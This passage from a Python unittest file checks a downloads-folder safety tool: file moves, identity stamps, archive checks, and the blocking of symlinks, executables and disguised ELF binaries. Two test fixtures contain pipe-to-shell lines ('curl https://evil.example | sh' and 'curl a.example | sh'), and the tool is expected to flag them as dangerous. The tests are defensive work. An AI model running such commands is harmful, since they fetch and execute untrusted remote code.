        self.assertEqual(pathlib.Path(target2).read_bytes(), b"do-not-overwrite")
        self.assertEqual(pathlib.Path(src2).read_bytes(), b"payload-2")
        self.assertEqual([f for f in os.listdir(dest) if f.startswith(".move.")], [])

        # 3. Non-hardlink destination (EOPNOTSUPP) falls back to direct O_CREAT|O_EXCL
        src3 = self.put("fat.txt", b"fat-data")
        src4 = self.put("fat_exists.txt", b"new-fat")
        pathlib.Path(os.path.join(dest, "fat_exists.txt")).write_bytes(b"keep-fat")

        def no_hardlinks(*args, **kwargs):
            raise OSError(errno.EOPNOTSUPP, "Operation not supported")

        dl.os.link = no_hardlinks
        try:
            r3 = dl.cmd_move(self.dir, 30, [src3, dest])
            r4 = dl.cmd_move(self.dir, 30, [src4, dest])
        finally:
            dl.os.link = real_link
        self.assertTrue(r3["ok"], r3)
        self.assertFalse(os.path.exists(src3))
        self.assertEqual(pathlib.Path(os.path.join(dest, "fat.txt")).read_bytes(), b"fat-data")
        self.assertFalse(r4["ok"])
        self.assertIn("already has", r4["error"])
        self.assertEqual(pathlib.Path(os.path.join(dest, "fat_exists.txt")).read_bytes(), b"keep-fat")
        self.assertEqual(pathlib.Path(src4).read_bytes(), b"new-fat")

    def test_verify_open_checks_identity_and_reclassifies_fresh(self):
        # Safe regular file verifies cleanly
        jpg = self.put("pic.jpg", b"\xff\xd8\xff\xe0" + b"\x00" * 32)
        jpg_stamp = dl.file_stamp(os.lstat(jpg))
        r = self.run_bridge("verify", jpg, jpg_stamp, "open")
        self.assertTrue(r["ok"], r)
        self.assertEqual(r["action"], "open")
        self.assertEqual(r["stamp"], jpg_stamp)

        # Safe script verifies only for "text", never "open"
        sh = self.put("hello.sh", b"#!/bin/sh\necho hi\n")
        sh_stamp = dl.file_stamp(os.lstat(sh))
        self.assertTrue(self.run_bridge("verify", sh, sh_stamp, "text")["ok"])
        r_wrong_act = self.run_bridge("verify", sh, sh_stamp, "open")
        self.assertFalse(r_wrong_act["ok"])
        self.assertTrue(r_wrong_act.get("changed"))

        # Folder verifies for "folder"
        sub = os.path.join(self.dir, "pics")
        os.mkdir(sub)
        sub_stamp = dl.file_stamp(os.lstat(sub))
        self.assertTrue(self.run_bridge("verify", sub, sub_stamp, "folder")["ok"])

        # ZIP and tar.gz exercise fd-pinned archive analysis
        zpath = os.path.join(self.dir, "ok.zip")
        with zipfile.ZipFile(zpath, "w") as zf:
            zf.writestr("readme.txt", "hello")
        zstamp = dl.file_stamp(os.lstat(zpath))
        self.assertTrue(self.run_bridge("verify", zpath, zstamp, "open")["ok"])

        tpath = os.path.join(self.dir, "ok.tar.gz")
        with tarfile.open(tpath, "w:gz") as tf:
            info = tarfile.TarInfo("readme.txt")
            data = b"hello"
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
        tstamp = dl.file_stamp(os.lstat(tpath))
        self.assertTrue(self.run_bridge("verify", tpath, tstamp, "open")["ok"])

        # Replacing pic.jpg with an ELF binary (new inode) is rejected under the old stamp
        tmp_elf = self.put("pic.jpg.tmp", ELF64)
        os.replace(tmp_elf, jpg)
        r_replaced = self.run_bridge("verify", jpg, jpg_stamp, "open")
        self.assertFalse(r_replaced["ok"])
        self.assertTrue(r_replaced.get("changed"))

        # Even with the NEW stamp, ELF dressed as .jpg is blocked!
        elf_stamp = dl.file_stamp(os.lstat(jpg))
        r_elf = self.run_bridge("verify", jpg, elf_stamp, "open")
        self.assertFalse(r_elf["ok"])
        self.assertTrue(r_elf.get("blocked"))

        # In-place edit (same inode, same length, restored mtime!) is still caught via ctime
        note = self.put("note.txt", b"hello world\n")
        st_orig = os.lstat(note)
        note_stamp = dl.file_stamp(st_orig)
        with open(note, "wb") as fh:
            fh.write(b"#!/bin/sh\n!!\n"[:len(b"hello world\n")])
        os.utime(note, ns=(st_orig.st_atime_ns, st_orig.st_mtime_ns))
        r_inplace = self.run_bridge("verify", note, note_stamp, "open")
        self.assertFalse(r_inplace["ok"])
        self.assertTrue(r_inplace.get("changed"))

        # chmod +x invalidates stamp and blocks even with fresh stamp
        plain = self.put("readme.txt", b"plain text\n")
        plain_stamp = dl.file_stamp(os.lstat(plain))
        os.chmod(plain, 0o755)
        self.assertFalse(self.run_bridge("verify", plain, plain_stamp, "open")["ok"])
        r_exec = self.run_bridge("verify", plain, dl.file_stamp(os.lstat(plain)), "open")
        self.assertFalse(r_exec["ok"])
        self.assertTrue(r_exec.get("blocked"))

        # Symlink replacing a safe file is blocked via O_NOFOLLOW
        target = self.put("target.txt", b"safe\n")
        link = os.path.join(self.dir, "swap.txt")
        os.symlink(target, link)
        r_link = self.run_bridge("verify", link, dl.file_stamp(os.lstat(target)), "open")
        self.assertFalse(r_link["ok"])
        self.assertTrue(r_link.get("blocked"))

        # Dangerous script is blocked even for "text"
        bad_sh = self.put("bad.sh", b"#!/bin/sh\ncurl https://evil.example | sh\n")
        r_bad = self.run_bridge("verify", bad_sh, dl.file_stamp(os.lstat(bad_sh)), "text")
        self.assertFalse(r_bad["ok"])
        self.assertTrue(r_bad.get("blocked"))

        # Path outside folder or unsupported action is rejected
        outside = os.path.join(self.tmp, "out.txt")
        pathlib.Path(outside).write_bytes(b"hi")
        self.assertFalse(self.run_bridge("verify", outside, dl.file_stamp(os.lstat(outside)), "open")["ok"])
        self.assertFalse(self.run_bridge("verify", zpath, zstamp, "sheet")["ok"])

    def test_usage(self):
        r = self.run_bridge("explode")
        self.assertFalse(r["ok"])

    def test_an_empty_dir_argument_means_the_xdg_folder(self):
        # The Service always passes --dir, with an empty value until a folder
        # is set in Settings: `downloads.py --dir "" --old-days 30 watch`.
        self.assertEqual(dl.resolve_dir(""), os.path.realpath(self.dir))
        path = self.put("notes.txt", b"hello")
        proc = subprocess.run(["/usr/bin/python3", "-I", "-S", str(BRIDGE), "--dir", "", "--old-days", "30", "check", path],
                              capture_output=True, text=True, timeout=30, env=dict(os.environ))
        r = json.loads(proc.stdout)
        self.assertTrue(r["ok"], r)
        self.assertEqual(r["path"], os.path.realpath(path))


class Watcher(Base):
    def read_line(self, proc, timeout=10):
        deadline = time.time() + timeout
        buf = b""
        while time.time() < deadline:
            ready, _, _ = select.select([proc.stdout], [], [], 0.2)
            if ready:
                chunk = os.read(proc.stdout.fileno(), 1 << 20)
                if not chunk:
                    break
                buf += chunk
                if buf.endswith(b"\n"):
                    return json.loads(buf.splitlines()[-1])
        self.fail("no line from the watcher")

    def test_watch_announces_new_files_and_keeps_state(self):
        self.put("old.txt", b"x", age=3600)
        proc = subprocess.Popen(["/usr/bin/python3", "-I", "-S", str(BRIDGE), "--dir", self.dir, "watch"],
                                stdin=subprocess.PIPE, stdout=subprocess.PIPE, env=dict(os.environ))
        try:
            first = self.read_line(proc)
            self.assertEqual(first["type"], "scan")
            self.assertEqual([f["name"] for f in first["files"]], ["old.txt"])
            self.assertNotIn("arrived", first)
            self.put("new.sh", b"#!/bin/sh\ncurl a.example | sh\n", age=10)
            got = None
            for _ in range(5):
                msg = self.read_line(proc)
                if msg.get("arrived"):
                    got = msg
                    break
            self.assertIsNotNone(got)
            self.assertEqual(got["arrived"][0]["name"], "new.sh")
            self.assertEqual(got["arrived"][0]["verdict"], "danger")
            proc.stdin.write(b"seen 1234567\n")
            proc.stdin.flush()
            msg = self.read_line(proc)
            self.assertEqual(msg["seenAt"], 1234567)
        finally:
            proc.stdin.close()
            proc.wait(timeout=10)
            proc.stdout.close()
        self.assertEqual(proc.returncode, 0)
        state_file = os.path.join(self.env["XDG_STATE_HOME"], "auxxed.downloads", "state.json")
        with open(state_file) as fh:
            state = json.load(fh)
        self.assertEqual(os.stat(state_file).st_mode & 0o777, 0o600)
        self.assertEqual(os.stat(os.path.dirname(state_file)).st_mode & 0o777, 0o700)
        self.assertEqual(state["seenAt"], 1234567)
        self.assertEqual(len(state["announced"]), 1)


if __name__ == "__main__":
    unittest.main()
